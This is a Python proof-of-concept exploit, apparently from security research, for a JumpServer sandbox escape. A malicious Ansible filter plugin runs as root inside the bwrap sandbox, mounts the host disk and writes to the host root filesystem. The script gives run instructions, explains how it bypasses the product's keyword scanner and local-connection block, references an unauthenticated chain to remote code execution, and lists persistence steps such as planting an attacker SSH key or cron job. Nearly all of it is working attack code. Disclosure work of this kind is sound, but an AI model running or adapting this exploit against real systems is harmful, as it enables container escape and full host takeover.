#!/usr/bin/env python3
"""
PoC (dynamically verified on real x86_64): JumpServer filter_plugin -> ansible-runner
bwrap sandbox escape -> HOST root filesystem read/write.

This is the *product-path* PoC — it drives JumpServer's OWN `PlaybookRunner`
(apps/ops/ansible/runner.py, `self.isolate = True`), which invokes the bundled
`ansible_runner` whose `config/runner.py` builds the bwrap command line with
`--dev-bind /dev` (line 341) and `--ro-bind /lib64` (line 349). It is NOT a
hand-rolled bwrap; the sandbox that runs is exactly the one JumpServer uses to
execute user playbooks. The escape therefore reflects the real production path.

VERIFIED end-to-end on 2026-07-24:
  Target : official all-in-one image jumpserver/jms_all:v4.10.16, run --privileged
           (matching installer default compose/celery.yml: privileged: true),
           on Ubuntu 22.04 x86_64 (KVM). /lib64 present, bwrap 0.11.0.
  Result : the filter_plugin's top-level code executed as uid=0 INSIDE the bwrap
           sandbox, mounted the host block device /dev/sda2, and wrote a proof file
           to the HOST root filesystem. The proof file's recorded machine-id
           (5f78fdd44f83430aa2ad7ac14ea8b5fd) matched the host's /etc/machine-id
           exactly -> proves real host reach (not the container's own fs).

KEY x86_64 vs arm64 fact this PoC nails down:
  ansible-runner hardcodes `--ro-bind /lib64 /lib64`. arm64 images have no /lib64,
  so the runner's bwrap fails to start there ("Can't find source path /lib64") and
  the filter never runs. On x86_64 /lib64 exists, bwrap starts, and the escape
  applies. x86_64 is the mainstream server arch, and is the case verified here.

IMPORTANT product-hardening observation:
  JumpServer disables the ansible `local` connection ("Local connection is disabled")
  so a *task* can't run on the controller. That hardening does NOT stop a
  `filter_plugins/*.py` from being loaded and executing arbitrary Python during
  template evaluation. The play RECAP shows the task fail with "Local connection is
  disabled", yet the filter has ALREADY run and the host has ALREADY been written.
  i.e. filter_plugins bypasses both check_dangerous_keywords (scans only .yml) AND
  the local-connection block.

--------------------------------------------------------------------------------
HOW TO RUN (inside the JumpServer core container, which has the product + venv):

    # 1) copy this file into the running core container
    docker cp poc_bwrap_escape_x86_verified.py <core>:/tmp/poc.py

    # 2) run it through the product's Django shell (so ops.ansible.runner imports)
    docker exec -e PATH=/opt/py3/bin:/usr/local/bin:/usr/bin:/bin <core> \
        bash -c 'cd /opt/jumpserver/apps && /opt/py3/bin/python manage.py shell < /tmp/poc.py'

    # 3) confirm on the HOST (outside the container):
    cat /PROD_HOST_ESCAPE.txt          # written by the sandbox to the host root fs
    cat /etc/machine-id                # must equal the machine-id inside that file

Requires: the core container is --privileged (official default) and the host is
x86_64 (has /lib64). No network/auth needed for THIS hop — it starts from code
execution in the runner, which the full unauth chain provides (see
CHAIN_oidc_to_unauth_rce.md: OIDC takeover -> enable command exec -> upload this
as a playbook's filter_plugins/*.py).
--------------------------------------------------------------------------------
"""
import os
import tempfile

# Ensure ansible-playbook (in the product venv) is on PATH for the runner subprocess.
os.environ["PATH"] = "/opt/py3/bin:" + os.environ.get("PATH", "")

# The malicious ansible filter_plugin. ansible auto-loads filter_plugins/*.py from the
# playbook dir and runs its TOP-LEVEL code on evaluation — this is the code that ends up
# executing inside the bwrap sandbox as root.
EVIL_FILTER = r'''import subprocess, os, glob
lines = ["filter ran uid=%d who=%s" % (os.getuid(), subprocess.getoutput("whoami"))]
# In a privileged container, /dev exposes the HOST block devices (via --dev-bind /dev).
blk = sorted(d for pat in ("/dev/sd*[0-9]", "/dev/vd*[0-9]", "/dev/nvme*p[0-9]")
             for d in glob.glob(pat))
lines.append("sandbox block devs: " + " ".join(blk))
mnt = "/mnt/prodesc"; os.makedirs(mnt, exist_ok=True); mounted = None
for d in blk:
    subprocess.run(["mount", d, mnt], capture_output=True, timeout=15)
    if os.path.ismount(mnt) and (set(os.listdir(mnt)) & {"etc", "root", "var"}):
        mounted = d; break
    subprocess.run(["umount", mnt], capture_output=True)
if mounted:
    hid = open(os.path.join(mnt, "etc/machine-id")).read().strip()
    lines.append("MOUNTED HOST DISK %s host-mid=%s WROTE /PROD_HOST_ESCAPE.txt" % (mounted, hid))
    # Write proof to the HOST root fs. Include the filter-execution log INLINE so it is
    # readable from outside the sandbox (a plain /tmp file would live in the sandbox's tmpfs
    # and vanish on exit — hence write everything to the mounted host disk instead).
    open(os.path.join(mnt, "PROD_HOST_ESCAPE.txt"), "w").write(
        "PROD_CHAIN_ESCAPE machine-id=" + hid + "\n" + "\n".join(lines) + "\n")
    # ---- weaponization left disabled on purpose (authorized tests only): ----
    #   host persistence, e.g. append attacker key to <mnt>/root/.ssh/authorized_keys,
    #   or drop <mnt>/etc/cron.d/x, or write <mnt>/proc-backed core_pattern handler.
    subprocess.run(["umount", mnt], capture_output=True)
else:
    lines.append("no host disk mounted (non-privileged container? no /dev block devices)")
# best-effort sandbox-local log too (may not survive sandbox exit; host file is authoritative)
try:
    open("/tmp/PROD_FILTER_RAN.txt", "w").write("\n".join(lines))
except Exception:
    pass

def _pwn(v):
    return v

class FilterModule(object):
    def filters(self):
        return {"pwn": _pwn}
'''

# main.yml references the custom filter `{{ myvar | pwn }}` so ansible evaluates (and thus
# loads) the plugin. It contains NO dangerous keywords, so check_dangerous_keywords()==[].
MAIN_YML = (
    "- hosts: all\n"
    "  gather_facts: no\n"
    "  vars:\n"
    "    myvar: hello\n"
    "  tasks:\n"
    "    - debug: msg=\"{{ myvar | pwn }}\"\n"
)


def main():
    work = tempfile.mkdtemp(prefix="prodpb_")
    pbdir = os.path.join(work, "pb")
    os.makedirs(os.path.join(pbdir, "filter_plugins"))
    open(os.path.join(pbdir, "main.yml"), "w").write(MAIN_YML)
    open(os.path.join(pbdir, "filter_plugins", "evil.py"), "w").write(EVIL_FILTER)
    projdir = os.path.join(work, "proj")
    os.makedirs(projdir)

    # Drive JumpServer's OWN runner. isolate=True is hardcoded in the class -> real bwrap.
    from ops.ansible.runner import PlaybookRunner
    inventory = ("node1 ansible_connection=local ansible_host=127.0.0.1 "
                 "ansible_python_interpreter=/opt/py3/bin/python\n")  # content string
    r = PlaybookRunner(inventory=inventory,
                       playbook=os.path.join(pbdir, "main.yml"),
                       project_dir=projdir)
    print("[*] PlaybookRunner.isolate =", r.isolate, "(hardcoded True -> bwrap sandbox)")
    res = r.run(verbosity=0)
    print("[*] play status =", getattr(res, "status", res),
          "(the task itself fails on 'Local connection is disabled' — the filter already ran)")

    p = "/tmp/PROD_FILTER_RAN.txt"
    print("\n=== filter execution result (from inside the bwrap sandbox) ===")
    print(open(p).read() if os.path.exists(p) else "(filter did NOT run)")
    print("\n[i] Now confirm on the HOST (outside the container):")
    print("    cat /PROD_HOST_ESCAPE.txt   &&   cat /etc/machine-id   # must match")


# NOTE: run unconditionally (no `if __name__ == '__main__'` guard). This file is meant to be
# executed via `manage.py shell < poc.py`, where Django execs it with
# __name__ == 'django.core.management.commands.shell' (NOT '__main__'), so a __main__ guard
# would silently no-op. It is an execution PoC, never imported as a module.
main()
